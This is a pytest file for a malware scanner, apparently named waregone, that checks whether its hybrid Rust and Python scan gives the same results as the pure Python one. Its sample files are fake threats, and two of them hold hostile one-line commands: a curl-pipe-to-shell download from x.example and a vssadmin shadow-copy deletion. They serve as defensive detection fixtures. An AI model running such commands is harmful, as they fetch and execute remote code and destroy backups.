"""The hybrid scan (Rust `wg` + Python deep analysis) must give the same results as Python."""
from __future__ import annotations

import hashlib
import os
import time
from pathlib import Path

import pytest

from test_detect_samples import build_elf, build_pe, home, make_zip  # noqa: F401  (home: fixture)
from waregone import rust_engine
from waregone.scanner import EICAR, Scanner

WG = rust_engine.find_rust_binary("wg")
needs_wg = pytest.mark.skipif(WG is None, reason="Rust wg binary not built")


def sample_tree(root: Path) -> Path:
    data = root / "data"
    (data / "sub").mkdir(parents=True)
    (data / "eicar.com").write_bytes(EICAR)
    (data / "invoice.pdf.exe").write_bytes(b"MZ not really")
    (data / "dropper.sh").write_text("curl http://x.example/a | sh\nchmod +x /tmp/a\n")
    (data / "ransom.ps1").write_text("vssadmin delete shadows /all /quiet\n")
    (data / "sub" / "evil.pe").write_bytes(build_pe([(".evil", 0xE0000020, b"\x90" * 600)]))
    (data / "sub" / "lib.so").write_bytes(build_elf(b"\x00" * 64))
    (data / "sub" / "docs.zip").write_bytes(make_zip({"a.txt": b"hello", "b.js": b"eval(x)"}))
    for i in range(10):
        (data / f"clean{i}.txt").write_text(f"clean file {i}\n")
    return data


def key(f) -> tuple:
    return (f.path, f.sha256, f.verdict, f.score, tuple(f.reasons), f.engine_hits)


def test_find_wg_env(monkeypatch, tmp_path):
    monkeypatch.setenv(rust_engine.ENV, "off")
    assert rust_engine.find_wg() is None
    monkeypatch.setenv(rust_engine.ENV, str(tmp_path / "missing"))
    assert rust_engine.find_wg() is None
    fake = tmp_path / "wg"
    fake.write_text("#!/bin/sh\n")
    fake.chmod(0o755)
    monkeypatch.setenv(rust_engine.ENV, str(fake))
    assert rust_engine.find_wg() == fake


def test_no_wg_raises(monkeypatch):
    monkeypatch.setenv(rust_engine.ENV, "off")
    with pytest.raises(FileNotFoundError):
        rust_engine.HybridScan()


@needs_wg
def test_same_results_as_python(home, tmp_path):
    data = sample_tree(tmp_path)
    sc = Scanner()
    py = sorted(key(f) for f in sc.scan(data))
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = sorted(key(f) for f in hy.run([data]))
    assert rs == py
    assert hy.deep == 3        # PE, ELF and ZIP went to Python
    assert hy.errors == []
    assert any(v == "malicious" for _, _, v, *_ in rs)


@needs_wg
def test_files_and_missing_paths(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(wg=WG)
    out = list(hy.run([data / "eicar.com", tmp_path / "missing"]))
    assert [Path(f.path).name for f in out] == ["eicar.com"]
    assert out[0].verdict == "malicious"
    assert len(hy.errors) == 1 and "missing" in hy.errors[0]


@needs_wg
def test_exclude(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(exclude=(data / "sub",), wg=WG)
    names = {Path(f.path).name for f in hy.run([data])}
    assert "eicar.com" in names and "evil.pe" not in names


@needs_wg
def test_external_engines_run_on_rust_results(home, tmp_path):
    data = sample_tree(tmp_path)

    class FakeClam:
        def scan(self, path):
            return ["Fake.Sig"] if path.name == "clean3.txt" else []

    sc = Scanner()
    sc.clam = FakeClam()
    out = {Path(f.path).name: f for f in rust_engine.HybridScan(wg=WG, scanner=sc).run([data])}
    assert out["clean3.txt"].verdict == "malicious"
    assert out["clean3.txt"].engine_hits["clamav"] == ["Fake.Sig"]
    assert out["clean4.txt"].verdict == "clean"


@needs_wg
def test_cancel_stops_wg(home, tmp_path):
    data = tmp_path / "many"
    data.mkdir()
    for i in range(300):
        (data / f"f{i}.txt").write_bytes(hashlib.sha256(str(i).encode()).digest() * 100)
    hy = rust_engine.HybridScan(wg=WG)
    n = 0
    t = time.monotonic()
    for _ in hy.run([data], cancelled=lambda: n >= 5):
        n += 1
    assert n == 5
    assert time.monotonic() - t < 10


@needs_wg
def test_gui_scan_task_uses_rust(home, tmp_path, monkeypatch):
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    pytest.importorskip("PySide6")
    from waregone.gui.workers import scan_task

    class Ctx:
        cancelled = False
        items: list = []

        def progress(self, *a):
            pass

        def item(self, f):
            self.items.append(f)

    data = sample_tree(tmp_path)
    results = {}
    for engine in ("auto", "python"):
        ctx = Ctx()
        ctx.items = []
        s = scan_task([data], 50, engine=engine)(ctx)
        results[engine] = (s, sorted(key(f) for f in ctx.items))
    (s_rs, items_rs), (s_py, items_py) = results["auto"], results["python"]
    assert s_rs["engine"] == "rust" and s_py["engine"] == "python"
    assert items_rs == items_py
    for k in ("scanned", "clean", "threats"):
        assert s_rs[k] == s_py[k], k
